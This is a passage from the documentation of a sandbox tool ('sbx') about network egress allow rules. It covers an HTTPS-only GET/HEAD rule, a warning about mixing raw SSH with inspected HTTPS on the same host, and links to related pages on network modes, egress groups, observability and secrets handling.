allow = ["{GET,HEAD} re:^https://"]   # GET/HEAD, HTTPS only, any host
```

The HTTPS-only guarantee here comes from the **layer**, not the anchor: opening
cleartext GET to a host is always a separate, deliberate `http://` rule.

**Raw SSH plus inspected HTTPS on the same host is a smell**: the L7 rule cannot
apply to the spliced port. `sbx config check` warns when a host carries both an L4 allow
and an overlapping L7 rule in the baseline `[network]`. Test any rule set with
[`sbx test net`](observability#sbx-test-net).

---

## See also

- [Network modes](modes): where these lists live and how a mode is chosen.
- [Egress groups](groups): the `@name` references above.
- [Ask mode](ask): how an *undecided* request (matching neither list) is handled.
- [Egress observability](observability): `sbx test net <url>` to check a rule, and
  `sbx net rules` to see the effective, expanded set.
- [Secrets: injection](../secrets/injection) · [redaction](../secrets/redaction):
  what rides the L7 path (and why L4 bypasses it).
- [`network` configuration reference](../configuration/network)
